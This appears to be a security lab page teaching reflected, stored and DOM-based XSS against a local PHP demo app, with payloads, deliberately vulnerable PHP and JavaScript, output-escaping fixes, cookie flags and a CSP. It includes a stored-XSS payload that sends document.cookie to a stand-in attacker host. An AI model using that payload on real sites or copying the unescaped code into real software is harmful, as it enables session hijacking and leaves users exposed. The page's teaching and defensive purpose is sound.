# Cross-Site Scripting (XSS) — Examples & Defences

A focused lab on the three kinds of XSS, each with a payload to try, why it fires, and the exact fix.
XSS is **A03: Injection** in the OWASP Top 10. Use the kit's two apps: the **vulnerable-demo**
(`workspace/php/vulnerable-demo/`) shows the holes; the **secure-app** shows them closed.

> Ethics: only ever run these against the kit on your own machine. XSS against a site you don't own is
> an offence under the Computer Misuse Act.

## The one-sentence cause
The browser can't tell *your data* from *the page's code*. If user input reaches HTML/JS without being
**escaped for the context it lands in**, the browser executes it. The fix is always the same idea:
**escape on output, for the right context**, and add defence-in-depth (CSP).

---

## 1. Reflected XSS (input echoed straight back)
The payload is in the request and is reflected into the response immediately.

**Try it (vulnerable-demo):**
```
http://localhost:8080/code/php/vulnerable-demo/?q=<script>alert('reflected')</script>&name=x
```
The `q` value is printed into the page unescaped, so the `<script>` runs.

**Vulnerable code:**
```php
echo "You searched for: " . $_GET['q'];          // raw -> script executes
```
**Fix — escape on output:**
```php
echo "You searched for: " . htmlspecialchars($_GET['q'], ENT_QUOTES, 'UTF-8');
```
In the secure-app, `e()` wraps `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')` and **every** view uses it,
so `<script>` is rendered as the literal text `&lt;script&gt;` and never executes.

## 2. Stored (persistent) XSS (payload saved, served to others)
The payload is written to the database and runs for **every** later viewer — the dangerous kind.

**Scenario:** a user registers with a display name of
```
<script>fetch('https://evil.example/c?'+document.cookie)</script>
```
If a list page prints names unescaped, the script runs in each admin's browser that opens the list
(stealing session cookies, acting as them).

**Vulnerable:**
```php
foreach ($rows as $r) echo "<li>{$r['name']}</li>";   // stored payload runs for everyone
```
**Fix:** escape on output (same `e()`), and set cookies **HttpOnly** so script can't read them:
```php
foreach ($rows as $r) echo "<li>" . e($r['name']) . "</li>";
```
The secure-app does both: views escape every value, and `Session` sets `HttpOnly` + `SameSite=Strict`,
so even a successful injection can't read the session cookie.

## 3. DOM-based XSS (the sink is in JavaScript)
No server round-trip: client-side JS takes attacker-controlled input and writes it into the DOM.

**Vulnerable JS:**
```js
document.getElementById('out').innerHTML = location.hash.slice(1);   // #<img src=x onerror=alert(1)>
```
`innerHTML` parses and runs the markup.

**Fix — use a safe sink, not a markup sink:**
```js
document.getElementById('out').textContent = location.hash.slice(1); // inert text, never executed
```
Rule: write user data with `textContent` / `setAttribute`, never `innerHTML` / `document.write` /
`eval`. The secure-app's `validate.js` only ever sets `textContent`.

---

## Defence-in-depth: Content-Security-Policy
Even with a missed escape, a strict CSP can stop the script from running. The secure-app's middleware
sets:
```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'
```
`script-src 'self'` blocks inline `<script>` and external script origins, so an injected inline payload
is refused by the browser — a second line behind output-escaping. (Production can tighten further with
per-request **nonces**.)

## The checklist
- [ ] Escape on **output**, for the context (HTML body, attribute, JS, URL, CSS) — not just on input.
- [ ] Prefer a template engine / helper that auto-escapes (here, `e()` in every view).
- [ ] In JS, use `textContent`/`setAttribute`; never `innerHTML`/`eval` with user data.
- [ ] Cookies `HttpOnly` + `SameSite` so a stolen-cookie payload fails.
- [ ] A strict **CSP** as defence-in-depth.
- [ ] Validate input (allow-list) too — belt and braces, but **escaping on output is the real fix**.

## Verify the fix (secure-app)
Open the secure-app and submit a name like `<script>alert(1)</script>` through registration/create;
view it on the dashboard — it appears as literal text, the alert never fires, and the CSP would block
it even if a view forgot to escape.
